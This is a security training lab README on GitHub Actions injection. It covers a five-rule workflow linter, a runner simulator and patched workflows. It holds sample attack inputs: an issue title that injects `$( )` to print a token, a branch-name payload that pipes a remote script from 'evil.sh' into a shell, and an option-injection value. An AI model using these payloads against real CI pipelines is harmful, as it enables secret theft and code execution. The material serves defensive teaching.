# Lab 12.2 — GitHub Actions injection linter (and a runner simulator to prove it)

**Difficulty:** ★★☆☆☆ · **Time:** 1.5–2 hours · **Deps:** Python 3 stdlib + `bash` (PyYAML used if present, not required)

## Goal
CI workflows are code that runs with secrets, triggered by strangers. In this lab you:

1. Write a linter for workflow YAML that flags the five patterns behind most real Actions compromises:

   | Rule | What it catches |
   |---|---|
   | GHA001 | `${{ github.event.issue.title }}` (or another attacker-controlled field) expanded inside a `run:` script |
   | GHA002 | `pull_request_target`/`workflow_run` + `actions/checkout` of the PR head (poisoned pipeline execution) |
   | GHA003 | `permissions: write-all`, or no `permissions:` at all |
   | GHA004 | `uses:` pinned to a tag/branch instead of a 40-hex commit SHA |
   | GHA005 | self-hosted runner on a trigger outsiders control |

2. Prove that GHA001 is real: `exploit/simulate_runner.py` replays what the runner does (expand expressions → write script → `bash -e`). A malicious issue title makes the vulnerable workflow print the (fake) token, and the patched workflow just prints the title.
3. Get the patched workflows to zero findings without losing functionality: a benign "crash" issue still gets labelled.

```
 lab layout
 ├── vulnerable/workflows/triage.yml, pr-preview.yml
 ├── patched/workflows/triage.yml, pr-preview.yml
 ├── exploit/lint_workflows.py     the linter (GHA001-GHA005)
 ├── exploit/miniyaml.py           purpose-built YAML-subset parser (fallback when PyYAML is absent)
 ├── exploit/parser_selftest.py    miniyaml vs PyYAML differential test + edge cases
 ├── exploit/simulate_runner.py    expression expansion + bash, exactly in the runner's order
 ├── exploit/events/*.json         malicious and benign webhook payloads
 ├── exploit/exploit.py            lint + simulate, prints EXPLOIT SUCCEEDED / FAILED
 └── test.sh                       runs everything with both parsers
```

## Setup
```bash
cd modules/12-secure-sdlc-supply-chain/labs/actions-injection-lint
python3 exploit/simulate_runner.py vulnerable/workflows/triage.yml issues exploit/events/issue-opened-malicious.json
python3 exploit/simulate_runner.py patched/workflows/triage.yml    issues exploit/events/issue-opened-malicious.json
bash test.sh
```

## Steps
1. **Read `vulnerable/workflows/triage.yml`** and write down, for each `${{ }}`, who controls the value. `github.repository` and `github.event.issue.number` are safe. The title and the comment body are typed by anyone with a GitHub account.
2. **Run the simulator** with the malicious title `App crash$(echo "PWNED token=$GH_TOKEN" >&2) on login`. Look at the script it generated: the `$( )` is now *syntax* in the script, so bash runs it. Then try the comment payload. Why do single quotes in `echo '${{ ... }}'` not help?
3. **Patch `triage.yml`:** move every untrusted value into `env:` and reference `"$TITLE"`. Re-run the simulator. The payload is now printed literally, because bash expands a variable *once* and never re-parses its value as code.
4. **Read `pr-preview.yml`.** Explain why `pull_request_target` + checkout of `head.sha` + `npm ci` gives a fork author code execution with `PREVIEW_DEPLOY_TOKEN` and a write token. List three places their code runs (install scripts, the `build` script, a modified local action or config file).
5. **Write the linter** from the rule table, or read `exploit/lint_workflows.py` and extend it. Parse with PyYAML when available. Otherwise write a small indentation-based parser, and test it against PyYAML (see `parser_selftest.py`). Note the trap: PyYAML parses the key `on:` as boolean `True` (YAML 1.1).
6. **Patch `pr-preview.yml`** (or compare with `patched/`), then run `bash test.sh`.

## Hints
<details><summary>Hint 1: which fields are attacker-controlled?</summary>

Anything free-text that the event's *sender* chooses: `issue.title/body`, `pull_request.title/body/head.ref/head.label`, `comment.body`, `review.body`, `review_comment.body`, `discussion.title/body`, `pages.*.page_name`, `commits.*.message` and `author.name/email`, `head_commit.message` and author, `github.head_ref`, `workflow_run.head_branch`. Branch names are a classic: `a";curl${IFS}evil.sh|sh;#` is a valid git ref name. Usernames (`user.login`) are restricted to `[A-Za-z0-9-]` and are not an injection vector.
</details>

<details><summary>Hint 2: why pull_request_target exists, and how to use it safely</summary>

`pull_request` from a fork runs with a read-only token and no secrets, which is safe for untrusted code. `pull_request_target` runs the *base* branch's workflow with secrets, which is meant for labelling or commenting on PRs *without running their code*. The bug is adding `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}` and then building. The safe split: build untrusted code under `pull_request` and upload an artifact. A separate `workflow_run` job with secrets downloads the artifact and treats it as **data** (no executing it, no extracting it over the workspace without validation).
</details>

<details><summary>Hint 3: parsing YAML without PyYAML</summary>

Workflows use a small subset: block mappings, block sequences, `- key: value` items, block scalars (`|`, `|-`, `>`), quoted scalars, `[a, b]` and comments. A trick for `- key: value`: rewrite the line in place as `key: value` indented to the column after `- `, then parse a mapping at that indent. See `miniyaml._seq`.
</details>

## Solution

**Full walkthrough: [SOLUTION.md](SOLUTION.md)**
<details><summary>Patched triage.yml (key lines)</summary>

```yaml
permissions: {}
jobs:
  triage:
    permissions:
      issues: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with: { persist-credentials: false }
      - name: Label by title
        env:
          TITLE: ${{ github.event.issue.title }}
          NUMBER: ${{ github.event.issue.number }}
        run: |
          echo "New issue: $TITLE"
          if [[ "$TITLE" == *crash* ]]; then gh issue edit "$NUMBER" --add-label bug; fi
```
</details>

<details><summary>Patched pr-preview.yml (design)</summary>

- Trigger `pull_request` (fork PRs: read-only token, no secrets). `permissions: contents: read`.
- GitHub-hosted ephemeral runner, not `self-hosted`.
- `npm ci --ignore-scripts` (Module 12 §7: install scripts are code).
- Every action pinned to a full SHA, with the tag in a comment so Dependabot/Renovate can still propose updates.
- `tj-actions/changed-files` replaced with one line of `git diff`. The most secure dependency is the one you don't take.
- Deployment (which needs the secret) moves to a separate `workflow_run` workflow that only consumes the artifact.

> The SHAs in `patched/` illustrate the format. Before you copy one, resolve it yourself: `git ls-remote https://github.com/actions/checkout refs/tags/v4.2.2`, and check that the commit is in the upstream repo, not a fork network commit (GitHub serves fork commits under the parent's URL).
</details>

## Why the patch works
- **Expression injection** is a template-injection bug (Module 07). The runner renders `${{ }}` into the script *source* and then hands it to bash. With `env:`, the value goes into the process environment instead. `"$TITLE"` is expanded by bash once, as a word, with no further parsing of `$( )`, `;` or quotes inside the value. Same code/data separation as a bound SQL parameter.
- **Least-privilege `permissions:`** caps the blast radius of any remaining bug: an injected command with `issues: write` can spam labels, but it can't push code, create releases or edit workflows.
- **SHA pinning** makes the action's code immutable. A tag is a mutable pointer: in March 2025 an attacker with a stolen token repointed almost all `tj-actions/changed-files` tags to a commit that dumped runner memory (including secrets) into build logs (CVE-2025-30066).
- **Not covered:** a pinned action can still be malicious or vulnerable (review what you pin, and remember transitive actions: a composite action can `uses:` something unpinned). An `env:` value is still dangerous if the script then `eval`s it or passes it to a program as an *option* (`git checkout "$BRANCH"` where the branch is `--upload-pack=...`). Use `--`. Neither fixes a malicious *dependency* executed by `npm ci`.

## Detection idea
- Run the linter (or `zizmor`, `actionlint` + shellcheck, Semgrep's GitHub Actions rules, OpenSSF Scorecard's Token-Permissions/Pinned-Dependencies checks) on every PR that touches `.github/`, and protect `.github/workflows/` with CODEOWNERS.
- Org-wide: set the default `GITHUB_TOKEN` permission to read-only, require approval for workflows from first-time contributors, and restrict which actions may run (allowlist, or "require SHA pinning" where your plan supports it).
- Runtime: watch audit logs for workflow runs from forks that access secrets, unexpected `git push` from Actions tokens, and egress from runners to non-allowlisted hosts (StepSecurity Harden-Runner-style egress policy).

## Stretch goals
1. Add GHA006: `actions/checkout` without `persist-credentials: false` in a job that later runs third-party code (the token sits in `.git/config`).
2. Track taint through `steps.<id>.outputs.*` and `$GITHUB_ENV`: an earlier step that writes the PR title into `GITHUB_ENV` makes it an environment variable for every later step, and writing attacker-controlled *names* (`NODE_OPTIONS`, `LD_PRELOAD`) is code execution.
3. Emit SARIF and upload it with `github/codeql-action/upload-sarif` so findings show up in code scanning.
4. Resolve every tag to a SHA via the GitHub API and write the pinned file automatically (what `pinact` and `ratchet` do).
